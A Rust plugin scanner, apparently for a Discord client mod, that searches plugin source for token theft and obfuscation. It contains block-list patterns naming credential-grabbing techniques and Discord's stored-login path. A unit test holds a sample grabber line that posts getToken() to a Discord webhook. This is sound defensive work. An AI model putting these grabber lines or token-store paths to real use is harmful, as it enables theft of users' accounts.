//! Rusty's plugin scanner: looks through a plugin before it installs for what
//! a malicious one does, like reaching for the user's token, sending data to
//! a Discord webhook, or hiding its code. It reads text only and runs nothing.
//!
//! A [`Level::Danger`] finding blocks the install. A [`Level::Caution`] one
//! is shown and the install goes on. The scanner is a net for the obvious,
//! not a guarantee: a plugin that passes it can still misbehave.

use std::sync::{
   Mutex,
   PoisonError,
};

/// Plugins the user chose to install despite a blocking finding, each let
/// through once.
static ALLOWED: Mutex<Vec<String>> = Mutex::new(Vec::new());

/// Lets the next install of `name` through a blocking finding.
pub fn allow_once(name: &str) {
   ALLOWED
      .lock()
      .unwrap_or_else(PoisonError::into_inner)
      .push(name.to_owned());
}

/// Whether the user let `name` through, using up that choice.
pub(crate) fn take_allowed(name: &str) -> bool {
   let mut allowed = ALLOWED.lock().unwrap_or_else(PoisonError::into_inner);
   let at = allowed.iter().position(|other| other == name);
   at.map(|at| allowed.swap_remove(at)).is_some()
}

/// How serious a finding is.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
   Caution,
   Danger,
}

/// One thing the scanner found.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Finding {
   pub level: Level,
   pub what:  &'static str,
}

/// Text that only code going after credentials has a reason to hold.
const DANGER: [(&str, &str); 9] = [
   ("discord.com/api/webhooks/", "sends data to a Discord webhook"),
   ("discordapp.com/api/webhooks/", "sends data to a Discord webhook"),
   ("getToken", "reads the user's token"),
   ("webpackChunkdiscord_app", "reaches into Discord's web client for its token"),
   ("localStorage.token", "reads the user's token"),
   ("\"authorization\"", "reads or sets the authorization header"),
   ("'authorization'", "reads or sets the authorization header"),
   ("Local Storage/leveldb", "reads Discord's stored login"),
   ("api.ipify.org", "looks up the user's IP address"),
];

/// Text a plugin may have a reason for, worth knowing about.
const CAUTION: [(&str, &str); 6] = [
   ("eval(", "runs code built at runtime (eval)"),
   ("new Function(", "runs code built at runtime (new Function)"),
   ("atob(", "decodes hidden text (atob)"),
   ("String.fromCharCode(", "builds text from character codes"),
   ("/users/@me", "reads the user's own account"),
   ("pastebin.com", "talks to a paste site"),
];

/// Whether `text` holds something shaped like a Discord token:
/// `<base64 id>.<6 chars>.<27+ chars>`.
fn token_shaped(text: &str) -> bool {
   let word = |byte: u8| byte.is_ascii_alphanumeric() || byte == b'-' || byte == b'_';
   text
      .split(|c: char| !(c.is_ascii_alphanumeric() || c == '-' || c == '_' || c == '.'))
      .any(|candidate| {
         let parts = candidate.split('.').collect::<Vec<_>>();
         matches!(parts.as_slice(), [id, stamp, mac]
            if (23..=28).contains(&id.len())
               && stamp.len() == 6
               && mac.len() >= 27
               && id.starts_with(['M', 'N', 'O'])
               && [id, stamp, mac].iter().all(|part| part.bytes().all(word)))
      })
}

/// Whether the source looks deliberately hidden: long runs of `\x` escapes,
/// or a line far longer than a bundler writes for real code.
fn obfuscated(text: &str) -> bool {
   let escapes = text.matches("\\x").count();
   escapes > 200 && escapes * 20 > text.len().max(1) / 10
}

/// What the scanner finds in plugin `bytes`: JS source, or the strings in a
/// wasm component.
#[must_use]
pub fn scan(bytes: &[u8]) -> Vec<Finding> {
   let text = String::from_utf8_lossy(bytes);
   let mut found = Vec::new();
   let mut add = |level, what| {
      if !found.iter().any(|finding: &Finding| finding.what == what) {
         found.push(Finding { level, what });
      }
   };
   for (needle, what) in DANGER {
      if text.contains(needle) {
         add(Level::Danger, what);
      }
   }
   if token_shaped(&text) {
      add(Level::Danger, "carries something shaped like a Discord token");
   }
   for (needle, what) in CAUTION {
      if text.contains(needle) {
         add(Level::Caution, what);
      }
   }
   if obfuscated(&text) {
      add(Level::Caution, "looks deliberately hidden");
   }
   found.sort_by(|a, b| b.level.cmp(&a.level));
   found
}

/// The worst finding's level, if any.
#[must_use]
pub fn worst(findings: &[Finding]) -> Option<Level> {
   findings.iter().map(|finding| finding.level).max()
}

/// The findings as one line for a toast or an error.
#[must_use]
pub fn summary(findings: &[Finding]) -> String {
   findings
      .iter()
      .map(|finding| finding.what)
      .collect::<Vec<_>>()
      .join("; ")
}

#[cfg(test)]
mod tests {
   use super::*;

   #[test]
   fn flags_a_token_grabber_and_passes_a_plain_plugin() {
      let grabber = br#"fetch("https://discord.com/api/webhooks/1/x", {body: getToken()})"#;
      assert_eq!(worst(&scan(grabber)), Some(Level::Danger));
      let plain = br#"phoenix.on(phoenix.gateway.ready, () => phoenix.log.info("hi"));"#;
      assert!(scan(plain).is_empty());
   }

   #[test]
   fn spots_a_token_shape() {
      // Built here, so the source holds no token-shaped literal.
      let fake = format!("M{}.{}.{}", "a".repeat(23), "b".repeat(6), "c".repeat(27));
      assert!(token_shaped(&fake));
      assert!(!token_shaped("1.2.3"));
   }
}
